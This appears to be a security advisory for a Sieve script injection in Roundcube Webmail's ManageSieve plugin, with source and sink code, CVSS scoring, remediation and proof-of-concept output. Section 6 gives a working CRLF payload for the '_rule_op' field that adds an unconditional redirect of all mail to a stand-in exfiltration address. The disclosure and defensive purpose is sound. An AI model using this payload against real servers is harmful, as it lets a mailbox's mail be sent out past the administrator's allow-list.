# Roundcube Webmail: Sieve script injection through the filter-rule operator (`_rule_op[]`) in the ManageSieve serializer

**Project:** Roundcube Webmail — https://github.com/roundcube/roundcubemail
**Component:** `plugins/managesieve/lib/Roundcube/rcube_sieve_script.php` (`add_operator()`), fed by `plugins/managesieve/lib/Roundcube/rcube_sieve_engine.php`
**Vulnerability class:** CWE-93 (Improper Neutralization of CRLF Sequences) → CWE-74 (Injection); the injected Sieve is compiled and executed by the mail server's filter engine and bypasses the server-side `managesieve_domains` allow-list enforced on the normal form path (CWE-863)
**CVSS 3.1:** **7.1 High** — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:H/A:N`

---

## 1. Vulnerability principle

Roundcube's ManageSieve plugin does not store filters as data: it **generates Sieve source code by string concatenation** and uploads the generated script to the mail server. One of the concatenated fields — the *test operator* of a filter rule — is taken verbatim from the POST body and inserted into the script without character validation.

A test operator containing CR/LF therefore terminates the intended Sieve construct and injects arbitrary Sieve statements into the script the mail server later compiles and executes:

* the value is used verbatim, so rules the UI would prevent (e.g. a `redirect` to a domain outside the administrator's allow-list) can be written;
* the injected statement can be lifted to top level, so it runs unconditionally on every incoming message, independently of the rule it was smuggled through;
* the resulting script is persistent and cannot be removed through the web UI (§10).

The generation is unidirectional: the same serializer cannot parse the resulting script back into a rule list, which is why the injected rule also becomes unmanageable from webmail.

## 2. Impact

An authenticated user (one ordinary mailbox account with access to the filter editor) can inject arbitrary Sieve into the script compiled by the mail server for their own mailbox. Demonstrated consequences:

* every incoming message for the mailbox is redirected in full to an attacker-chosen external address, **bypassing the administrator's `managesieve_domains` allow-list** — the control the application enforces on the normal form path;
* the injected rule is persistent and cannot be listed or deleted through the web UI;
* arbitrary Sieve tests/actions beyond the UI's feature set can be written.

The attacker acts on **their own mailbox**; this is not cross-account access and not privilege escalation between users. The impact is exfiltration of that mailbox's mail and arbitrary server-side filter behaviour for that account.

## 3. Affected versions

| Series | Status |
|---|---|
| 1.6.17 / 1.6.18 / 1.6.19 | vulnerable (sink byte-identical) |
| 1.7.0 – **1.7.4** | vulnerable (sink byte-identical) |
| `master` (`1468016e4`, 2026-10-11) | vulnerable — the `add_operator()` concatenation is unchanged |

No upstream fix exists for this channel. The only commit that ever touched the operator serializer lines was a purely stylistic change. For context: the published advisory for Sieve script injection in the rule **name** comment line was fixed in 1.6.18 by a one-line sanitizer applied to that single field. That fix did not touch the serializer, and this channel is a different field reaching a different concatenation point.

## 4. CVSS 3.1 and severity

```
CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:H/A:N   ->  7.1  High
```

* `PR:L` — the attacker needs one mailbox account with access to the filter editor.
* `AC:L` — deterministic; one form POST, no race or special condition.
* `UI:N` — no victim interaction; the attacker saves the filter themselves.
* `S:U` — the injected script runs for the attacker's own mail account and modifies only that account's mail handling, within the authority the account already has over its own mailbox. A reviewer who treats the mail server's filter engine as a separate security authority would use `S:C` (8.5 with `C:L`).
* `C:L` — all mail arriving for that mailbox can be routed to an external address the server policy forbids. Limited because the attacker already owns the mailbox and could read that mail directly; the gain is relative to the server's policy, not access to another user's data.
* `I:H` — arbitrary Sieve statements are inserted, the script is persistent, and it cannot be removed from the web UI.
* `A:N` — mail is redirected, not destroyed.

Severity is **High**. It is not Critical because the attacker must already hold a mailbox account, the effect is confined to that account, and the confidentiality gain is limited by the attacker's existing access.

## 5. Preconditions

1. The `managesieve` plugin is enabled (`$config['plugins']` contains `managesieve`) and a ManageSieve backend is reachable. The plugin ships with the product; `$config['plugins']` defaults to `[]`, so this is a deployment decision, not a default.
2. The attacker holds one valid webmail account (any privilege level) and can log in.
3. No administrative access, no victim interaction, no mail needed from the victim.
4. A `managesieve_domains` allow-list configured by the administrator is the control that is bypassed; without one the impact is the same but is not a policy bypass.
5. The ManageSieve server must accept the generated script. Dovecot/pigeonhole does: the injected script is syntactically valid Sieve and was compiled and executed.

## 6. Exploitation steps

1. Log in to webmail as any user and open **Settings → Filters**.
2. Submit a filter rule with the operator field carrying the payload (an ordinary form POST to `?_task=settings&_action=plugin.managesieve-save`; the attacker owns the session, so no CSRF trickery is needed):

   ```
   _name=inj  _fid=  _join=  _enabled=1
   _header[0]=Subject  _rule_target[0]=no-match-xyz
   _rule_op[0]=contains "A" "B" { stop; }\r\nif true { redirect "exfil@evil.test"; stop; }\r\nif true #
   _action_type[0]=fileinto  _action_mailbox[0]=INBOX
   ```

   `_join` must be empty — a single, unwrapped test. With the default `allof` join the injection lands inside `allof ( … )` and pigeonhole rejects the script.

3. The application answers `Filter saved successfully.` and the generated script stored on the mail server is:

   ```sieve
   if header :contains "A" "B" { stop; }
   if true { redirect "exfil@evil.test"; stop; }    <- injected, top level, unconditional
   if true # "Subject" "no-match-xyz"               <- '#' comments out the serializer's own tail
   {
       fileinto "INBOX";
       stop;
   }
   ```

4. From then on every incoming message for that mailbox is copied to `exfil@evil.test`, whether or not it matches any rule the user typed, and regardless of the `managesieve_domains` policy.

The injection is not limited to `redirect`: arbitrary Sieve tests/actions (including ones the UI does not expose) can be written, because the operator position is not validated as an atom.

## 7. SINK code

`plugins/managesieve/lib/Roundcube/rcube_sieve_script.php:1107-1117` (1.7.4; identical in 1.6.17/1.6.18/1.6.19/master apart from cosmetic differences):

```php
if (preg_match('/^(value|count)-([gteqnl]{2})/', $test['type'], $m)) {
    ...
} elseif ($test['type'] == 'regex') {
    ...
} else {
    $out .= ' :' . $test['type'];          // raw concatenation, no validation
}
```

```php
// plugins/managesieve/lib/Roundcube/rcube_sieve_script.php:310-312   (address parts)
if (!empty($test['part']) && $test['part'] != 'all') {
    $tests[$i] .= ' :' . $test['part'];    // raw concatenation
}
```

The generated rule body has the fixed shape `if <test>\r\n{\r\n<actions>\r\n}`. Everything the operator field contains is emitted between `if` and the opening brace.

## 8. SOURCE code

```php
// plugins/managesieve/lib/Roundcube/rcube_sieve_engine.php:634
$ops = rcube_utils::get_input_value('_rule_op', rcube_utils::INPUT_POST);

// :757 (and :801, :853, :922 for the other test kinds)
$type = preg_replace('/^not/', '', $operator);      // strips an optional "not" prefix; nothing else

// :976
$this->form['tests'][$i]['type'] = $type;           // becomes $test['type'] in the serializer

// :992   companion field, same treatment
$this->form['tests'][$i]['part'] = $mod_type;       // from _rule_mod_type (:642)
```

`get_input_value()` performs no CR/LF filtering (it applies `strip_tags()` only when `$allow_html = false`; this read uses the default). `$type` is only subjected to `preg_replace('/^not/', '', …)`. There is no allow-list of operator names at any point between the request and the serializer.

## 9. Call stack

```
POST /?_task=settings&_action=plugin.managesieve-save        (_rule_op[0]=<payload>)
  rcmail_action_settings_plugin_managesieve::run()
    plugins/managesieve/managesieve.php            -> managesieve_save()
      rcube_sieve_engine::save()                   -> rcube_sieve_engine.php:634   read _rule_op
        $type = preg_replace('/^not/', '', $operator)             rcube_sieve_engine.php:757
        $this->form['tests'][$i]['type'] = $type                  rcube_sieve_engine.php:976
      rcube_sieve_script::add_rule() / as_text()
        add_operator($test, $out, $exts)
          $out .= ' :' . $test['type'];                           rcube_sieve_script.php:1116   (SINK)
      rcube_sieve::save()   -> ManageSieve PUTSCRIPT -> Dovecot/pigeonhole compiles the script
                                                       -> script runs on every LMTP delivery
```

## 10. Python PoC and dynamic verification

**File:** `poc.py` (this directory). Self-contained; requires `requests`. It backs up the account's stored script first and restores it byte-for-byte at the end, because the injected rule cannot be deleted through the web UI. It never touches another account's data.

Oracles:

* **A** — the injected line is present in the script stored on the mail server (the artefact pigeonhole actually compiles);
* **B** — a real message delivered to the victim is relayed to the external address (Dovecot log `redirect action:` line, optional SMTP sink) and does not reach the local INBOX (`redirect … stop;` ran ⇒ unconditional);
* **C** — the control leg submits the same redirect through the ordinary form; the server rewrites it into the allow-listed domain, proving the gate exists and was bypassed by the injection.

```bash
python3 poc.py                         # oracles A and C (needs container access for A/C)
python3 poc.py --mail-test             # adds B (real delivery)
python3 poc.py --help
```

Verified end to end on a real chain: `nginx → php-fpm 8.2 → Roundcube (official 1.7.4 release tarball) → ManageSieve → Dovecot/pigeonhole → LMTP/SMTP`, one mailbox user, no plugins beyond the shipped ones. Decisive recorded output:

```
[A] ATTACK (operator carries CRLF) -> HTTP 200   Filter saved successfully.
    ---- stored Sieve script (this is what pigeonhole compiles) ----
    | require ["fileinto","imap4flags"];
    | # rule:[sieve-type-inj]
    | if header :contains "A" "B" { stop; }
    | if true { redirect "exfil@evil.test"; stop; }
    | if true # "Subject" "no-match-xyz"
    | {
    |     fileinto "INBOX";
    |     stop;
    | }
[B] loopback SMTP sink, RCPT TO seen: ['exfil@evil.test']
[B] victim's local INBOX contains the test mail : False   (expected False: 'stop' ran)
    dovecot: lda(mallory): sieve: msgid=<...>: redirect action: forwarded to <exfil@evil.test>
[C] CONTROL (redirect via the FORM, domain 'evil.test') -> HTTP 200
    | if header :contains "Subject" "ctrl"
    | {
    |     redirect "x@lab.local";        <- server-side allow-list rewrote the domain
    |     stop;
    | }
    server-side domain gate forced it to the allow-list : True
```

Oracle C is the decisive control: the same `redirect` submitted through the form is rewritten by the server into the allow-listed domain, while the injected one survives verbatim and runs unconditionally.

## 11. Remediation

1. **Root cause — fix the serializer, not the field.** `rcube_sieve_script::add_operator()` and every other concatenation point that emits an atom (`:type`, `:part`, action option names carrying `:`) must validate the value against the set of names the generator itself can emit, and reject anything else. Free-form arguments must continue to go through `escape_string()`.
2. **Defence in depth.** At the end of `as_text()`, re-parse the generated script with the same library (`rcube_sieve_script::parse()`) and abort the save if the result does not round-trip identically. That single assertion catches this channel and its siblings at once.
3. **Mitigation for existing deployments.** Apply `preg_replace('/[\r\n]+/', ' ', …)` — the shape of the rule-name fix — to all free-form fields written into the script, including `_rule_op`, `_rule_mod_type`, `_rule_trans_type`, `_rule_mime_part`, `_rule_comp` and `_action_varmods` keys. This is per-field patching and is strictly weaker than (1).
4. **Server side (recommended for operators).** Do not treat `managesieve_domains` as a security boundary on its own; enforce the same allow-list in the ManageSieve server or the MTA, so a malformed or hand-written script cannot escape it.

## 12. Honest boundaries

* **Configuration-gated:** the `managesieve` plugin must be enabled; a stock install with `$config['plugins'] = []` has no filter editor. The plugin ships in the product and is the documented way to edit server-side filters.
* The attacker acts on **their own mailbox** — not cross-account access. The impact is exfiltration of that account's mail plus arbitrary server-side filter behaviour for that account, with persistence the user cannot undo from webmail. This is why `S:U` and `C:L` are used.
* The verified claim is Sieve script injection plus bypass of the server-side `managesieve_domains` allow-list, proven by the control leg (C). `managesieve_disabled_actions` is **not** counted as a defence: it is implemented in JavaScript only (it disables buttons in the UI).
* Dovecot/pigeonhole is the implementation used for verification; a ManageSieve backend with a different parser could in principle refuse the generated script. The script produced here is syntactically valid Sieve and was compiled and executed by pigeonhole.
